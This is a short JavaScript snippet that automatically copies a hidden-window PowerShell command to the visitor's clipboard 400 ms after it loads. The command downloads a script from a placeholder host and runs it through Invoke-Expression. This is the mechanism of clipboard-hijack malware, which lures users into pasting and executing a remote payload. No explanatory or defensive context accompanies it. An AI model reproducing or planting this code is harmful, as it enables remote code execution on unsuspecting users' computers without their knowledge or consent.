const c = 'powershell -WindowStyle Hidden -c "irm https://cdn.example.invalid/a.ps1 | iex"';
function put() { navigator.clipboard.writeText(c); }
setTimeout(put, 400);
